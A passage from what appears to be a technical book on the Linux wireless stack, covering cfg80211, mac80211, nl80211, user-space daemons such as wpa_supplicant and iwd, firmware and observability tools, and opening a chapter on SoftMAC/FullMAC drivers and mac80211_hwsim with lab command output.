### 10.5.4 SME: connection management for FullMAC

For FullMAC devices (and any driver that advertises it wants it), cfg80211
contains a small **SME** (station management entity) in `net/wireless/sme.c`. It
turns one `NL80211_CMD_CONNECT` into the auth→assoc sequence, retries across
BSSes of the same SSID, tracks connection state, and emits `NL80211_CMD_CONNECT`
(with a status), `ROAM` and `DISCONNECT` events. SoftMAC managed mode does **not**
use this path: there mac80211's own MLME runs the state machine (§10.7.2) and the
supplicant drives it step by step. This is the "SME in the kernel vs SME in user
space" distinction that explains why the same `wpa_supplicant` behaves
differently on an Intel card than on a Broadcom one.

### 10.5.5 rfkill, WoWLAN, PMSR, NAN and the WEXT shim

- **rfkill.** Every wiphy registers an rfkill instance; a hard block (hardware
  switch) or soft block (`rfkill block wifi`, `nmcli radio wifi off`) is handled
  in cfg80211 and stops the radio regardless of the daemons above.
- **WoWLAN.** `SET_WOWLAN` programs wake-on-wireless patterns (magic packet,
  disconnect, specific frames) so the firmware can wake the host; `SET_COALESCE`
  and `SET_REKEY_OFFLOAD` keep a connection alive across suspend.
- **PMSR / FTM.** Peer measurement (`PEER_MEASUREMENT_START` →
  `…_RESULT`/`…_COMPLETE`) implements **802.11mc Fine Timing Measurement** for
  ranging/indoor positioning; `get_ftm_responder_stats` reads responder counters.
- **NAN.** Neighbor Awareness Networking (`START_NAN`, `ADD_NAN_FUNCTION`,
  `NAN_MATCH` …) is a discovery/data framework on its own interface type, with
  its own multicast group and, in v7.3, kernel scheduling commands
  (`NAN_SET_LOCAL_SCHED`, `NAN_CHANNEL_EVAC`).
- **WEXT compat.** `net/wireless/wext-compat.c` translates the 1990s Wireless
  Extensions ioctls onto cfg80211 so legacy `iwconfig`/`iwlist` and `/proc/net/
  wireless` keep working when `CONFIG_CFG80211_WEXT` is set. It cannot express
  WPA, HT/VHT/HE/EHT, mesh or regulatory detail — use nl80211 (§10.8).

## 10.6 mac80211: the soft-MAC engine

`mac80211` implements the 802.11 MAC in software for SoftMAC drivers. A driver
registers a `struct ieee80211_hw` (describing queues, ciphers, capabilities and
the ~**130**-member `struct ieee80211_ops`) via `ieee80211_alloc_hw()` and
`ieee80211_register_hw()`. mac80211 then presents a `wiphy` to cfg80211 on the
driver's behalf, so the driver author implements only the low-level operations
(`tx`, `start`, `add_interface`, `config`, `conf_tx`, `ampdu_action`, `sta_state`
…) and mac80211 handles the protocol.

### 10.6.1 Capabilities and feature flags

`enum ieee80211_hw_flags` (59 flags in v7.3) tells mac80211 what the hardware
does so it can decide what to do in software. Key examples:

- `IEEE80211_HW_AMPDU_AGGREGATION` — hardware supports A-MPDU.
- `IEEE80211_HW_HAS_RATE_CONTROL` — the firmware picks rates (skip minstrel).
- `IEEE80211_HW_SUPPORTS_PS` / `SUPPORTS_DYNAMIC_PS` — power-save handling.
- `IEEE80211_HW_MFP_CAPABLE` — management-frame protection (PMF/802.11w).
- `IEEE80211_HW_AP_LINK_PS` — firmware tracks per-station PS in AP mode.
- `IEEE80211_HW_TX_AMSDU` / `SUPPORTS_TX_FRAG` — TX A-MSDU / fragmentation.

Band and generation capabilities (HT/VHT/HE/EHT, and the emerging UHR for Wi-Fi
8) are described per-band and parsed/built in `ht.c`, `vht.c`, `he.c`, `eht.c`,
`uhr.c` and `s1g.c` (802.11ah). `link.c` holds the **MLO** (multi-link
operation) machinery for 802.11be.

### 10.6.2 Rate control: minstrel_ht

The in-tree rate-control algorithm is **minstrel_ht**
(`rc80211_minstrel_ht.c`), the only one shipped in modern kernels (the old
`minstrel` and `pid` controllers were removed). It probes the rate/MCS space
statistically, maintaining per-rate success/throughput tables, and exposes them
in debugfs (`rc_stats`, `rc_stats_csv` per station — see §10.6.9). A driver whose
firmware does rate control sets `IEEE80211_HW_HAS_RATE_CONTROL` and minstrel_ht
is bypassed.

### 10.6.3 Aggregation: A-MPDU, Block Ack and A-MSDU

mac80211 negotiates **Block-Ack sessions** per TID and manages A-MPDU on both
sides: `agg-tx.c` drives the ADDBA/DELBA handshake and the TX aggregation
windows, `agg-rx.c` holds the RX reorder buffer that restores in-order delivery
after selective retransmission. The driver participates through the
`ampdu_action` op (start/stop/operational). **A-MSDU** (several 802.3 payloads in
one 802.11 frame) is formed on TX when `IEEE80211_HW_TX_AMSDU` is set and split
on RX by `ieee80211_amsdu_to_8023s()`. Both reduce per-frame overhead; see §5.4
for the on-air format.

### 10.6.4 Power save and PS-Poll

In managed mode mac80211 implements 802.11 power save: it sets the PM bit so the
AP buffers frames, then retrieves them with **PS-Poll** or by waking for the
appropriate beacon/TIM, honouring U-APSD for QoS. Dynamic PS balances latency
against power. On hardware that tracks this itself the relevant `HW_SUPPORTS_PS`
flags move the work into the driver/firmware.

### 10.6.5 Sequence numbers, fragmentation and duplicate handling

mac80211 assigns 802.11 sequence numbers on TX and, on RX, drops duplicates and
reassembles fragments before the frame leaves the RX handler chain. Fragmentation
is configured via the fragmentation threshold; most modern links disable it in
favour of aggregation.

### 10.6.6 Crypto: hardware offload vs software, and the key flags

When a key is installed (`add_key`), mac80211 asks the driver to program it into
hardware; if the driver declines or lacks the cipher, mac80211 falls back to
software crypto in `wpa.c`/`tkip.c`/`aes_*` using the kernel crypto API (which is
why the lab kernel selects AES/CCM/GCM/CMAC). The division of labour is encoded
in `enum ieee80211_key_flags`, which the driver sets to tell mac80211 what it
will and will not do:

- `IEEE80211_KEY_FLAG_GENERATE_IV` / `GENERATE_IV_MGMT` — hardware generates the
  packet number/IV, so mac80211 must leave or reserve space for it.
- `IEEE80211_KEY_FLAG_GENERATE_MMIC` / `GENERATE_MMIE` — hardware computes the
  TKIP Michael MIC / the management MIC element (BIP).
- `IEEE80211_KEY_FLAG_PAIRWISE` — this is a pairwise (not group) key.
- `IEEE80211_KEY_FLAG_SW_MGMT_TX` / `RX_MGMT` — management frames are handled in
  software for this key.
- `IEEE80211_KEY_FLAG_PUT_IV_SPACE` / `PUT_MIC_SPACE` / `RESERVE_TAILROOM` —
  headroom/tailroom bookkeeping for partial offload.
- `IEEE80211_KEY_FLAG_SPP_AMSDU` — SPP A-MSDU (the Wi-Fi 7 FragAttacks
  mitigation).

The pairwise transient keys themselves are derived in user space (the 4-way
handshake runs in the supplicant/authenticator, §9.5); only the installed keys
and the data-frame crypto live in the kernel.

### 10.6.7 TXQ, airtime fairness and AQL

Modern mac80211 replaces per-hardware-queue FIFOs with intermediate **software
TXQs** fed to the driver on demand (`ieee80211_tx_dequeue`). The queues run
FQ-CoDel to control bufferbloat, **airtime fairness** accounts the medium time
each station consumes so a distant slow client cannot starve the others, and
**AQL** (Airtime Queue Limits) bounds how many bytes sit in the hardware at once
so the fairness scheduler stays in control (`airtime.c`; debugfs `aqm`,
`aql_txq_limit`, `airtime_flags`). This is one of the most consequential
performance changes of the 5.x era. The knobs are live in debugfs — from the
lab's `/sys/kernel/debug/ieee80211/phy0/`:

```text
aql_txq_limit:  AC  AQL limit low  AQL limit high
                VO  5000           12000
                VI  5000           12000
                BE  5000           12000
                BK  5000           12000
aql_threshold:  24000
airtime_flags:  AIRTIME_TX (1)  AIRTIME_RX (2)
aqm:            fq_flows_cnt 4096  fq_backlog 0  fq_overlimit 0 ...
```

### 10.6.8 HT/VHT/HE/EHT, MLO and self-protected modes

The per-generation capability parsing/building lives in dedicated files
(`ht.c`…`uhr.c`). For **802.11be / Wi-Fi 7**, `link.c` implements **Multi-Link
Operation**: one logical **MLD** with several per-band links, created over
nl80211 with `ADD_LINK`/`REMOVE_LINK` and `ADD_LINK_STA`/`MODIFY_LINK_STA`, with
TID-to-link mapping (`SET_TID_TO_LINK_MAPPING`) and, in v7.3, MLO reconfiguration
and EPCS (`ASSOC_MLO_RECONF`, `EPCS_CFG`). `wbrf.c` coordinates wideband-RF
interference mitigation with the platform.

### 10.6.9 IBSS and mesh in mac80211

mac80211 implements **IBSS** (ad-hoc) and the full **802.11s mesh** stack in the
kernel: `mesh.c`, `mesh_hwmp.c` (the HWMP path-selection protocol),
`mesh_pathtbl.c`, `mesh_plink.c` (peer links) and `mesh_ps.c`. Mesh paths are
visible over nl80211 (`GET_MPATH`, `GET_MPP`) and configurable with
`iw … mesh`. Secured mesh (SAE authentication for peers) is driven from user
space by `wpa_supplicant`'s mesh mode or `authsae`; the kernel runs the data path
and HWMP (§10.9.2).

### 10.6.10 The RX/TX handler chains and debugfs

`rx.c` and `tx.c` are organised as ordered handler chains; each handler inspects
or transforms the skb and signals continue/drop/queue. Reading them top to bottom
is the clearest way to see the exact order of decryption, defrag, reorder and
decap. For observability mac80211 exposes a rich **debugfs** tree under
`/sys/kernel/debug/ieee80211/phyN/` (enabled by `CONFIG_MAC80211_DEBUGFS`):
per-phy files, per-netdev directories, and per-station directories under
`netdev:<if>/stations/<mac>/` with `flags`, `aid`, counters, `airtime` and the
minstrel `rc_stats`. §10.13 and `examples/stack/stack-introspect.sh` walk it.

## 10.7 nl80211: the netlink control plane

nl80211 is the kernel's modern wireless API. It is a **generic-netlink** family
(name `"nl80211"`) implemented in `net/wireless/nl80211.c`; `iw` is its reference
front end and `wpa_supplicant`/`iwd`/NetworkManager are its main consumers.

### 10.7.1 The command families

`enum nl80211_commands` holds well over 170 commands in v7.3. They group by
subsystem; the table below is a map, not an exhaustive list.

| Group | Representative `NL80211_CMD_*` |
|---|---|
| Wiphy / interface | `GET_WIPHY`, `SET_WIPHY`, `NEW_INTERFACE`, `SET_INTERFACE`, `DEL_INTERFACE` |
| Scan | `TRIGGER_SCAN`, `GET_SCAN`, `NEW_SCAN_RESULTS`, `ABORT_SCAN`, `START_SCHED_SCAN` |
| Connect (FullMAC/SME) | `CONNECT`, `DISCONNECT`, `ROAM`, `UPDATE_CONNECT_PARAMS` |
| MLME (SoftMAC/SME-in-userspace) | `AUTHENTICATE`, `ASSOCIATE`, `DEAUTHENTICATE`, `DISASSOCIATE`, `EXTERNAL_AUTH` |
| Keys / PMK | `NEW_KEY`, `SET_KEY`, `DEL_KEY`, `SET_PMKSA`, `SET_PMK`, `PORT_AUTHORIZED` |
| Station / mpath | `NEW_STATION`, `SET_STATION`, `GET_STATION`, `NEW_MPATH`, `GET_MPP` |
| AP | `START_AP`, `STOP_AP`, `SET_BEACON`, `SET_MAC_ACL` |
| Regulatory | `GET_REG`, `REQ_SET_REG`, `REG_CHANGE`, `RELOAD_REGDB`, `RADAR_DETECT` |
| Mesh / IBSS / OCB | `JOIN_MESH`, `JOIN_IBSS`, `JOIN_OCB`, `GET_MESH_CONFIG` |
| Survey / CQM | `GET_SURVEY`, `SET_CQM`, `NOTIFY_CQM` |
| Frame TX/register | `REGISTER_FRAME`, `FRAME`, `FRAME_TX_STATUS`, `REMAIN_ON_CHANNEL` |
| Control port (EAPOL) | `CONTROL_PORT_FRAME`, `CONTROL_PORT_FRAME_TX_STATUS` |
| P2P / NAN | `START_P2P_DEVICE`, `START_NAN`, `ADD_NAN_FUNCTION`, `NAN_MATCH` |
| Measurement | `PEER_MEASUREMENT_START/RESULT/COMPLETE`, `GET_FTM_RESPONDER_STATS` |
| MLO (Wi-Fi 7) | `ADD_LINK`, `REMOVE_LINK`, `ADD_LINK_STA`, `SET_TID_TO_LINK_MAPPING`, `ASSOC_MLO_RECONF`, `EPCS_CFG` |
| WoWLAN / power | `SET_WOWLAN`, `SET_POWER_SAVE`, `SET_REKEY_OFFLOAD`, `SET_COALESCE` |
| Vendor / test | `VENDOR`, `TESTMODE` |

![Figure 10.3: an nl80211 scan request and the resulting events over netlink](diagrams/ch10-nl80211.svg)

### 10.7.2 Multicast groups

Events are delivered on named multicast groups a listener subscribes to
(`#define NL80211_MULTICAST_GROUP_*`): **`config`** (interface/wiphy changes),
**`scan`** (scan started/done/aborted), **`regulatory`** (reg changes),
**`mlme`** (auth/assoc/connect/deauth/roam, CQM), **`vendor`**, **`nan`** and
**`testmode`** (the last only with `CONFIG_NL80211_TESTMODE`). `iw event`
subscribes to all of them and prints them live — it is the single most useful
debugging command for the control path (§10.13). In the lab kernel the family
and its six registered groups show up through `genl`:

```text
Name: nl80211
    ID: 0x1b  Version: 0x1  header size: 0  max attribs: 367
    multicast groups:
        #1:  ID-0x9  name: config    #4:  ID-0xc  name: mlme
        #2:  ID-0xa  name: scan      #5:  ID-0xd  name: vendor
        #3:  ID-0xb  name: regulatory  #6:  ID-0xe  name: nan
```

### 10.7.3 Where the MLME runs (the split that matters)

![Figure 10.4: where the 802.11 MLME runs — mac80211 vs user space](diagrams/ch10-mlme-split.svg)

Who executes the authentication/association exchange depends on the mode:

- **SoftMAC, managed, Open/PSK** — mac80211's MLME (`mlme.c`) runs the full
  auth→assoc→4-way state machine triggered by the supplicant's
  `AUTHENTICATE`/`ASSOCIATE` commands; the 4-way *key* handshake is EAPOL, which
  mac80211 passes to/from user space over the **control port**
  (`CONTROL_PORT_FRAME`) so the supplicant computes the keys and installs them
  with `NEW_KEY`.
- **FullMAC** — cfg80211's SME or the firmware runs it, driven by `CONNECT`.
- **WPA3-SAE / OWE / FILS** — the authentication cryptography runs **in user
  space** regardless of driver type: the supplicant/authenticator performs the
  exchange and the kernel is asked to send/accept the resulting auth frames via
  `EXTERNAL_AUTH` and `FRAME`. This is why SAE needs an up-to-date supplicant
  even though the data-frame crypto is in the kernel.

A WPA2 association watched with `iw event -t` in the lab makes the whole
control-plane sequence — scan, auth, assoc, connect, then the EAPOL 4-way
handshake as **control-port** frames — visible in order:

```text
wlan1 (phy #1): scan started
wlan1 (phy #1): scan finished: 2412 2417 ... 5825, ""
wlan1 (phy #1): auth 02:00:00:00:00:00 -> 02:00:00:00:01:00 status: 0: Successful
wlan1 (phy #1): assoc 02:00:00:00:00:00 -> 02:00:00:00:01:00 status: 0: Successful
wlan1 (phy #1): connected to 02:00:00:00:00:00
wlan0 (phy #0): ctrl. port TX status (cookie 5): acked   # EAPOL msg 1/4
wlan1 (phy #1): ctrl. port TX status (cookie 1): acked   # EAPOL msg 2/4
wlan0 (phy #0): ctrl. port TX status (cookie 6): acked   # EAPOL msg 3/4
wlan1 (phy #1): ctrl. port TX status (cookie 2): acked   # EAPOL msg 4/4
```

The four `ctrl. port TX status` lines are the 4-way handshake: the keys are
computed in `wpa_supplicant`/`hostapd` and the EAPOL frames ride the nl80211
control port. `wpa_cli status` then confirms the result —
`key_mgmt=WPA2-PSK`, `pairwise_cipher=CCMP`, `group_cipher=CCMP`,
`wpa_state=COMPLETED`.

### 10.7.4 nl80211 vs legacy WEXT

The 1990s **Wireless Extensions** ioctl API and its `iwconfig`/`iwlist`/`iwspy`
tools are deprecated: they predate WPA and cannot express HT/VHT/HE/EHT, mesh,
P2P, regulatory detail or MLO. The kernel keeps a WEXT→cfg80211 compatibility
shim (§10.5.5) only for old scripts. Everything written today — `iw`,
`wpa_supplicant`, `iwd`, NetworkManager, and the C/Go/Rust/Python examples in
Chapter 21 — speaks nl80211.

## 10.8 User-space components attached to the stack

Four daemons sit on top of nl80211. Their *configuration* is Chapter 13; here is
how each attaches to the stack and which part of nl80211 it drives.

### 10.8.1 wpa_supplicant

The reference station supplicant and AP authenticator library. Its `nl80211`
driver (`src/drivers/driver_nl80211.c`) is the default backend; it registers for
management frames, drives `AUTHENTICATE`/`ASSOCIATE` (or `CONNECT` on FullMAC),
runs the EAP, SAE, OWE and FILS state machines, performs the 4-way handshake over
the control port, and installs keys. It is controlled through a UNIX-socket
**control interface** (`wpa_cli`, `ctrl_interface=…`) and optionally a **D-Bus**
interface, **`fi.w1.wpa_supplicant1`**, which is what NetworkManager uses.

### 10.8.2 iwd

Intel's **iNet Wireless Daemon** is a leaner alternative built on the **ELL**
(Embedded Linux Library) with no external crypto dependency. Its design
philosophy is to push as much as possible into the kernel and firmware (it leans
on nl80211 offloads and keeps its own footprint small) and to be self-contained:
it has a built-in network-configuration/DHCP client (**netconfig**), so it can
bring a link all the way up without `dhclient`. It stores profiles under
`/var/lib/iwd/*.psk` and is driven over **D-Bus** as **`net.connman.iwd`**
(`iwctl` is the CLI). NetworkManager can use it instead of wpa_supplicant.

### 10.8.3 hostapd

The AP-side counterpart of wpa_supplicant from the same source tree. It drives
`START_AP`/`SET_BEACON`, manages associated stations (`NEW_STATION`), runs the
**authenticator** side of the 4-way handshake and the WPA3-SAE/OWE exchanges, and
embeds an **EAP server** and **RADIUS** client/server for WPA-Enterprise. It is
what turns a SoftMAC radio into a real access point; FullMAC parts usually cannot
run hostapd because the MAC is in firmware.

### 10.8.4 NetworkManager

The high-level connection manager most desktops run. It does not speak nl80211
for Wi-Fi association itself; it delegates to a **backend** — `wpa_supplicant`
(default) or `iwd` (`wifi.backend=iwd`) — over D-Bus, while handling profiles,
addressing, DNS, VPNs and policy, and exposing everything on
**`org.freedesktop.NetworkManager`** (`nmcli`, `nmtui`) plus **dispatcher**
scripts on connection changes. `systemd-networkd` is the headless alternative,
usually paired with `wpa_supplicant@.service`.

A single managed connection therefore crosses: NetworkManager → (D-Bus) →
wpa_supplicant → (nl80211) → cfg80211/mac80211 → driver → firmware → radio. The
`examples/stack/stack-dbus.sh` probe dumps the D-Bus object trees of all three
daemons from the lab.

## 10.9 Wi-Fi Direct, mesh, and the authentication offload boundary

### 10.9.1 Wi-Fi Direct (P2P)

Wi-Fi Direct is implemented by `wpa_supplicant`'s P2P code over the nl80211 P2P
interface types (`P2P_DEVICE`, then `P2P_GO`/`P2P_CLIENT`) and the off-channel
primitives (`REMAIN_ON_CHANNEL`, `FRAME`). The `P2P_DEVICE` vif
(`START_P2P_DEVICE`) is a management-only interface used for discovery and
negotiation before a group is formed; the group owner then behaves like a small
AP. `wpa_cli p2p_*` commands drive it.

### 10.9.2 802.11s mesh

The mesh **data path and HWMP routing** run in mac80211 (§10.6.9); **peering and
authentication policy** run in user space. An open mesh can be joined with `iw …
mesh join`; a secured mesh uses SAE, driven by `wpa_supplicant` in mesh mode
(`mode=5`) or by `authsae`, with the kernel carrying the frames.

### 10.9.3 The 802.1X / wired analogy

The control-port concept is borrowed straight from 802.1X on wired LANs: until
the 4-way handshake authorises the port, only EAPOL frames pass. nl80211 models
this explicitly — `CONTROL_PORT_FRAME` carries EAPOL, and `PORT_AUTHORIZED`
signals that the controlled port is open — so the kernel can enforce the same
"authenticate before you can send data" rule that a managed switch enforces on a
copper port.

## 10.10 Regulatory data and firmware on disk

Two kinds of binary blobs feed the stack from `/lib/firmware` (package
`linux-firmware`, plus `wireless-regdb`).

**The regulatory database.** `regulatory.db` and its detached signature
`regulatory.db.p7s` (from `wireless-regdb`) are loaded by cfg80211 at first use;
`crda` and the per-country text files it used are obsolete since Linux 4.15. Keep
`CONFIG_CFG80211_REQUIRE_SIGNED_REGDB` on (§12).

**Device firmware.** Nearly every chip needs firmware loaded at probe:

| Vendor | Driver(s) | Firmware path |
|---|---|---|
| Intel | `iwlwifi` | `iwlwifi-*.ucode`, `.pnvm` (Wi-Fi 6E/7 platform NVM) |
| Qualcomm/Atheros | `ath10k`, `ath11k`, `ath12k` | `ath1*k/**/firmware-*.bin`, board files |
| MediaTek | `mt76*` | `mediatek/mt7*` |
| Realtek | `rtw88`, `rtw89` | `rtw88/`, `rtw89/` |
| Broadcom | `brcmfmac` | `brcm/brcmfmac*.bin` + per-board `.txt`/NVRAM |
| Marvell/NXP | `mwifiex` | `mrvl/`, `nxp/` |

Firmware is both a trust anchor and a frequent source of fixes; keep
`linux-firmware` current (§12). Driver internals are Chapter 11.

## 10.11 The device model: sysfs, debugfs, udev, systemd, initramfs

- **sysfs.** Each radio appears as `/sys/class/ieee80211/phyN` (with `index`,
  `name`, `macaddress`, `device/` back-link); each interface as
  `/sys/class/net/<if>` with a `phy80211` symlink back to its wiphy. This is how
  `iw` and the examples map interfaces to radios.
- **debugfs.** `/sys/kernel/debug/ieee80211/phyN/` (mac80211) and cfg80211's own
  nodes expose counters, per-station state, rate-control tables and the AQL/
  airtime knobs (§10.6.10).
- **udev / naming.** udev renames interfaces using *predictable network interface
  names* (e.g. `wlp3s0` from PCI topology, or `wlan0` where disabled); rules can
  also set MAC randomisation and trigger firmware load.
- **systemd.** Templated units wire the daemons to interfaces:
  `wpa_supplicant@wlan0.service`, `hostapd.service`, `iwd.service`,
  `NetworkManager.service`; `systemd-networkd` consumes `.network` units.
- **initramfs / boot.** Wireless root or boot-time networking needs the driver,
  `cfg80211`/`mac80211`, the firmware and a supplicant in the **initramfs**
  (`dracut --add wifi` / an `initramfs-tools` hook) — otherwise the radio comes
  up only after `/` is mounted.

## 10.12 Alternative and legacy stacks

Not everything goes through mac80211:

- **FullMAC drivers (e.g. `brcmfmac`)** bypass mac80211 entirely and talk
  cfg80211→firmware (§10.2); the "stack" below cfg80211 is the vendor firmware.
- **The old `ieee80211`/softmac subsystem** (the `ipw2100`/`ipw2200`,
  `ieee80211softmac` era) predated mac80211 and is long removed; its descendants
  were converted to mac80211. You may still meet it in historical code and in the
  Intel `ipw*` out-of-tree drivers.
- **staging / out-of-tree drivers** (some Realtek `rtl8*` vendor trees) ship
  their own partial MAC and bypass parts of the stack; prefer the in-tree
  `rtw88`/`rtw89` where possible.

## 10.13 Tracing and observability

The control and data paths are both highly observable:

- **`iw event -t`** — live nl80211 multicast events (scan/mlme/reg/config): the
  first tool to reach for when a connection misbehaves.
- **mac80211 tracepoints** — `/sys/kernel/debug/tracing/events/mac80211/` and
  `cfg80211/` (ftrace/`trace-cmd`/`perf`) trace every driver op and MLME step;
  defined in `net/mac80211/trace.h` and `net/wireless/trace.h`.
- **debugfs** — `/sys/kernel/debug/ieee80211/` for per-phy/-station state and
  rate-control tables (§10.6.10).
- **`iw … station dump` / `survey dump`** — live link, airtime and channel-busy
  stats over nl80211.

The `examples/stack/` scripts collect all of this from the lab VM:
`stack-introspect.sh` (modules, sysfs/debugfs, `iw list`), `stack-nl80211.sh`
(the generic-netlink family, commands, features, WEXT shim), `stack-assoc.sh` (a
full WPA2 association with the resulting nl80211 and debugfs state) and
`stack-dbus.sh` (the iwd/NetworkManager/wpa_supplicant D-Bus trees). Their real
output is in `results/stack-*.txt`.

## 10.14 Component → source → package → talks to

| Component | Kernel/source | Package | Talks to |
|---|---|---|---|
| cfg80211 | `net/wireless/` | kernel (`CONFIG_CFG80211`) | nl80211 ↑, drivers/mac80211 ↓, regdb |
| mac80211 | `net/mac80211/` | kernel (`CONFIG_MAC80211`) | cfg80211 ↑, SoftMAC driver ↓ |
| nl80211 | `net/wireless/nl80211.c` | kernel (in cfg80211) | user space ↔ cfg80211 |
| SoftMAC driver | `drivers/net/wireless/<v>/` | kernel + `linux-firmware` | mac80211 ↑, chip ↓ |
| FullMAC driver | `drivers/net/wireless/<v>/` | kernel + `linux-firmware` | cfg80211 ↑, firmware ↓ |
| `iw` | iproute-adjacent (libnl) | `iw` | nl80211 |
| wpa_supplicant | hostap tree | `wpasupplicant` | nl80211; D-Bus `fi.w1.wpa_supplicant1` |
| hostapd | hostap tree | `hostapd` | nl80211; RADIUS |
| iwd | iwd + ELL | `iwd` | nl80211; D-Bus `net.connman.iwd` |
| NetworkManager | NM tree | `network-manager` | wpa_supplicant/iwd over D-Bus |
| wireless-regdb | `regulatory.db(.p7s)` | `wireless-regdb` | cfg80211 via `request_firmware()` |
| firmware | `/lib/firmware/<v>/` | `linux-firmware` | the driver via `request_firmware()` |
| `mac80211_hwsim` | `drivers/net/wireless/virtual/` | kernel (`CONFIG_MAC80211_HWSIM`) | mac80211 (virtual radios, §20/§22) |

## 10.15 A timeline of the Linux wireless stack

![Figure 10.5: a timeline of the Linux wireless stack](diagrams/ch10-stack-timeline.svg)

| When | Milestone |
|---|---|
| 2007 (2.6.22) | `mac80211` merged (from the Devicescape stack) |
| 2007–08 (2.6.23–28) | `nl80211` + `cfg80211` and the regulatory core |
| 2009 (2.6.29–30) | CRDA + `wireless-regdb`; **minstrel** rate control; 802.11s mesh |
| 2011–13 (3.x) | **minstrel_ht**; Wi-Fi Direct (P2P); maturing VHT (Wi-Fi 5) |
| 2018 (4.15) | in-kernel signed `regulatory.db`; **CRDA retired** |
| 2018–19 | **WPA3/SAE** paths (`EXTERNAL_AUTH`), **FTM/PMSR** ranging; iwd matures |
| 2019–20 (5.1–5.7) | **airtime fairness** + **AQL**; HE (Wi-Fi 6), then 6 GHz / 6E |
| 2022–24 (6.x) | **EHT** (Wi-Fi 7), **MLO** multi-link, 320 MHz, MLD |
| 2025–26 (7.x) | MLO reconfiguration/EPCS; **UHR** (Wi-Fi 8) groundwork (`uhr.c`) |

Version attributions are approximate to the merge cycle; exact commits can be
confirmed in the kernel git history. The lab in Chapter 20 pins Linux 7.3 so the
nl80211 command set, feature flags and debugfs layout quoted above are
reproducible.


# 11. Drivers in Depth

Chapter 10 described the stack a frame passes through; this chapter is about the
layer that actually talks to silicon. A Linux Wi-Fi driver is small compared to
the subsystem above it — most of the 802.11 state machine lives in `mac80211`
or in the chip's firmware — but it is where bus handling, firmware loading,
regulatory hints and the vendor's quirks all meet. All in-tree drivers register
with `cfg80211` (directly or through `mac80211`) and live under
`drivers/net/wireless/<vendor>/`.

Two things make this chapter different from a hardware catalogue. First, exactly
one of these drivers needs no hardware: `mac80211_hwsim`, the virtual radio this
book's lab is built on, and the one you can follow along with. Second, the real
families are best understood not chip by chip but by the *contract* each driver
signs with the kernel — SoftMAC or FullMAC — so that is where we start.

> Cross-references: the stack layering and the SoftMAC/FullMAC split at a glance
> are in §10.2; `nl80211` in §10.3; the firmware overview in §10.4; hardening the
> driver surface (blacklisting, lockdown, signed modules/regdb) in §12; monitor
> mode and radiotap on the air in §17; kernel-tree geography and the patch
> workflow in §22. This chapter goes under the hood of all of them.

## 11.1 Two driver contracts: SoftMAC and FullMAC

§10.2 drew the line: a **SoftMAC** driver sits on top of `mac80211` and lets the
host run the 802.11 MAC; a **FullMAC** driver sits directly on `cfg80211` and
lets the chip firmware run it. In code that difference is one struct. A SoftMAC
driver fills in an `ieee80211_hw` and a `struct ieee80211_ops`; a FullMAC driver
fills in a `wiphy` and a `struct cfg80211_ops`. The callback set each provides is
the clearest definition of what the driver is responsible for.

![Figure 11.1: the two driver contracts — SoftMAC fills in ieee80211_ops on mac80211, FullMAC fills in cfg80211_ops on cfg80211](diagrams/ch11-driver-contracts.svg)

### 11.1.1 What a SoftMAC driver implements (`ieee80211_ops`)

`ieee80211_ops` (in `include/net/mac80211.h`) has around seventy callbacks, but
only a handful are mandatory; the rest advertise optional offloads. The core a
driver must provide to bring a radio up:

| Callback | When `mac80211` calls it |
|---|---|
| `.tx` | hand a built 802.11 frame (an `skb`) to the hardware |
| `.start` / `.stop` | power the radio up / down (`.stop` takes a `suspend` flag) |
| `.add_interface` | a vif appears (station, AP, monitor, mesh…) |
| `.remove_interface` | that vif goes away |
| `.config` | retune channel/power (`config(hw, radio_idx, changed)`) |
| `.configure_filter` | set the RX filter (promiscuous, multicast, monitor) |

Beyond that, drivers add what their silicon can do: `.bss_info_changed` /
`.vif_cfg_changed` / `.link_info_changed` (BSS/association/MLO-link changes),
`.sta_add` / `.sta_remove` / `.sta_state` (per-peer state), `.set_key` (hardware
crypto), `.conf_tx` (EDCA/WMM queue parameters), `.hw_scan` (offloaded scan),
`.ampdu_action` (block-ack/aggregation), `.get_survey` (channel occupancy),
`.set_tim`, and dozens more. What a driver leaves `NULL`, `mac80211` either does
in software or treats as unsupported. That is the whole point of SoftMAC: the
driver says what the chip accelerates and `mac80211` covers the rest, which is
why monitor mode and injection work so consistently across SoftMAC cards (§17).

### 11.1.2 What a FullMAC driver implements (`cfg80211_ops`)

A FullMAC driver answers the higher-level `cfg80211_ops` (in
`include/net/cfg80211.h`) — commands that map almost one-to-one onto `nl80211`,
because the firmware, not the host, turns them into frames:

| Callback | Request from user space |
|---|---|
| `.scan` | scan and report BSSes |
| `.connect` / `.disconnect` | associate / leave (the firmware runs auth+4-way) |
| `.auth` / `.assoc` / `.deauth` / `.disassoc` | the finer-grained MLME path |
| `.start_ap` / `.change_beacon` / `.stop_ap` | run as an access point |
| `.add_key` / `.del_key` / `.set_default_key` | install keys |
| `.add_station` / `.del_station` / `.get_station` | manage peers |
| `.add_virtual_intf` / `.change_virtual_intf` | create/retype interfaces |
| `.set_wiphy_params`, `.set_pmksa`, `.external_auth` | tunables, PMKSA, SAE offload |

Notice what is *missing*: there is no `.tx` for 802.11 frames and no per-frame
MAC work, because the connection, the handshake and the ACKs happen inside the
chip. The host sees ordinary Ethernet-like data in and out plus these control
calls. The cost is visibility: monitor mode and injection are often limited or
absent (§17), and `external_auth` exists precisely so WPA3-SAE — which the
firmware cannot do alone — can be bounced back up to `wpa_supplicant`.

A useful half-truth: "SoftMAC = Atheros/Intel/MediaTek/Realtek PCIe, FullMAC =
Broadcom/Marvell and most SDIO." True often enough to predict behaviour, but the
real test is which ops struct the driver registers.

## 11.2 The one driver you can run: `mac80211_hwsim`

`mac80211_hwsim` is a fully functional SoftMAC driver whose "hardware" is a
software loopback. It lives at
`drivers/net/wireless/virtual/mac80211_hwsim_main.c` (the file was split out of
the old single `mac80211_hwsim.c`; a companion `mac80211_hwsim_nan.c` adds NAN).
It registers the full `ieee80211_ops` — about seventy callbacks, defined through
one `HWSIM_COMMON_OPS` macro — so to `mac80211` a hwsim radio is
indistinguishable from a real SoftMAC card. That is why it is the right worked
example for §11.7 and the foundation of this book's lab.

![Figure 11.2: mac80211_hwsim creates N virtual radios; frames loop through the kernel by default, or out to wmediumd over generic netlink for a modelled medium](diagrams/ch11-hwsim.svg)

### 11.2.1 What it emulates

Each hwsim "radio" is a complete `ieee80211_hw` with bands, channels and
HT/VHT/HE/EHT capability sets (the source carries `ht_cap`, `vht_cap`, `he_cap`
and `eht_cap` tables), so stations, APs, mesh, P2P, PMF, and Wi-Fi 6/7 features
including multi-link operation can all be exercised. When one hwsim radio
